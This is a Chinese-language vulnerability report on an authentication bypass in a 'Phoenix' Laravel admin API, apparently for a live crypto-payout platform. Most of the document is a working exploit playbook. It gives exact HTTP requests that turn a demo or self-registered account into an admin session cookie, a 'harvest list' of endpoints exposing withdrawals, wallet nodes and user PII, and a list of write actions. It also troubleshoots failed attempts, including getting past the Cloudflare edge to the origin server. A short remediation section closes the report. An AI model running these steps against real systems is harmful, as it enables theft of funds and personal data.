# Phoenix 后台管理 API 鉴权绕过：任意登录用户 → 完整资金面

## 1. 结论速览

- 组件/形态：Cloudflare 前置 → nginx → Laravel（Sanctum Bearer + 签名 cookie）；用户 ID 形如 24 位 hex（Mongo 风格 `_id`）。
- 缺陷点：`POST /admin/session` 只要求「请求者已登录」，**不校验管理员角色（roles），也不校验 cookie 载荷里的 `v` 字段（TOTP 完成标记）**，直接下发 `admin_access` 签名 cookie（payload `{"u":"<uid>","e":<exp>,"v":0}`）。
- 后台 API 的中间件只做「cookie 与 Bearer 是同一用户」的一致性校验，**没有 admin 角色校验**。
- 后果：任意自助注册账号（或目标自带的 `/auth/demo/testAccount` 一键 demo 号）可读 185 笔真实提现（含待审金额）、完整出款风控策略、全币种钱包节点（商户地址/余额）、64 页用户 PII，并具备提现审核/出款/建管理员等写权限。
- 严重度：critical（资金面 + 垂直到超管）。

## 2. 前置条件

1. 一个普通账号（下列任一）：
   - 站点可自助注册；或
   - 目标保留了 demo 端点 `POST /auth/demo/testAccount`，体 `{}` 直接返回 `{"user":{...,"roles":[],"permissions":[]},"token":"<id>|<明文>"}`。
2. 该账号 `roles` 为空、未开启 2FA（demo 号天然满足）。
3. 能直连目标 443（走代理注意 TLS/边缘差异，建议 `--noproxy '*'`）。

## 3. 复现步骤

### 步骤 0：基线（证明门禁确实存在）

不带任何凭据打后台 API：

```
POST /admin/wallet/withdrawals/list HTTP/1.1
Host: <BASE>
Content-Type: application/json
```

期望：400 `{"code":-1026,"message":"Your admin session has ended. Enter your 2FA code to continue."}`
无 token 调 `/admin/session` 期望 403。这一步是**必须的对照组**。

### 步骤 1：拿普通用户 Bearer

```
POST /auth/demo/testAccount HTTP/1.1
Host: <BASE>
Content-Type: application/json

{}
```

期望 200：

```json
{"user":{"_id":"<24位hex>","roles":[],"permissions":[], ...},
 "token":"<24位hex>|<明文token>"}
```

自助注册路径同理，只要能拿到 Sanctum Bearer 即可。

### 步骤 2：用普通用户换 admin cookie（核心绕过点）

```
POST /admin/session HTTP/1.1
Host: <BASE>
Authorization: Bearer <步骤1 token>
Content-Type: application/json
Accept: application/json

{}
```

期望响应：

```
HTTP/1.1 204 No Content
Set-Cookie: admin_access=eyJ...  (HTTPOnly? 视实现，见下文) ; path=/admin
Set-Cookie: XSRF-TOKEN=...
```

解 `admin_access` 第一段（base64url）：

```json
{"u":"<步骤1 的 _id>","e":<unix ts>,"v":0}
```

判据：`v=0` 依然下发 cookie → TOTP 未完成没有构成门禁；`u` 是自己的普通用户 ID → 没有角色检查。

### 步骤 3：用该 cookie 打后台 API 读资金面

关键点：`XSRF-TOKEN` cookie 值需 **URL 解码** 后放进 `X-XSRF-TOKEN` 头。

```
POST /admin/wallet/withdrawals/list HTTP/1.1
Host: <BASE>
Authorization: Bearer <步骤1 token>
Cookie: admin_access=<步骤2 cookie>; XSRF-TOKEN=<urlencoded xsrf>
X-XSRF-TOKEN: <url-decoded xsrf>
Content-Type: application/json

{}
```

期望 200（约 13KB）：

```json
{"total":185,
 "counts":{"review":19,"sending":8,"paid":125, ...},
 "stats":{"waitingUsd":39458.51,"paidTodayUsd":11430.54},
 "payouts":{"twoFactor":false, ...}}
```

注意 `payouts.twoFactor=false` —— 出款通道自身的 2FA 也被关着，进一步降低门槛。

### 步骤 4：扩展只读收割清单

| 接口 | 体 | 期望 | 价值 |
|---|---|---|---|
| `POST /admin/wallet/withdrawals/policy` | `{}` | 200 | 全量出款策略：币种、单笔/日限额、auto_max_usd、require_deposit 等 |
| `POST /admin/nodes/list` | `{}` | 200（约 100KB） | 全币种钱包节点、商户地址、余额 |
| `POST /admin/users/1` | `{}` | 200，`maxPages=64` | 用户 PII 分页 |
| `POST /admin/schema/users` | `{}` | 200 | 字段结构，含 `roles`、`tfa_onetime_key` |

### 步骤 5：写权限（谨慎，会产生真实后果）

同等鉴权口径下可用：`pay`（下发）、`verify`（确认）、`policy-save`（改风控阈值）、`createUser`（造管理员）。**没有明确授权不要执行**。

## 4. 判据汇总（避免误报）

成立需同时满足：

1. `/admin/session` 对 `roles:[]` 账号返回 204 且 `Set-Cookie: admin_access`；
2. cookie payload 中 `v=0`、`u` 为该普通用户；
3. 带该 cookie 打 `/admin/*` 返回 200 + 真实业务数据；
4. 对照组：去掉 cookie → 400 `code=-1026`；换成别人的 cookie（与 Bearer 不匹配）→ 同样 400。

第 4 步是排除「后台本来就全开放」的关键：它证明放行的来源就是这枚 cookie。

## 5. 失败时的常见原因

- **400 `-1026` / 401**：cookie 与 Bearer 不是同一用户；或 `admin_access` 已过期（看 payload `e`）；或路径前缀不是 `/admin`（cookie 的 `path=/admin`）。
- **419 / CSRF 相关**：漏了 `X-XSRF-TOKEN`，或用了未 URL 解码的原值。
- **403 调 `/admin/session`**：完全没带 Bearer，或 Bearer 已被服务端吊销。
- **404 且是 Cloudflare 页面**：请求打到了 CF 边缘而非源站，改直连/换出口 IP。
- **`/auth/demo/testAccount` 404**：demo 端点被关，改走正常注册拿账号，绕过链本身不受影响。
- **返回数据为空但 200**：账号所在业务域隔离（多租户/brand），换 demo 号或换注册渠道。

## 6. 修复建议（给防守方）

- `/admin/session` 必须校验 `roles` 是否包含管理员角色，并把 TOTP 完成状态（`v=1`）作为下发 cookie 的必要条件。
- 后台中间件在「cookie 与 Bearer 一致」之外，必须独立鉴权管理员角色（不要信任 cookie 里的自述）。
- `/auth/demo/testAccount` 在生产环境应彻底移除。
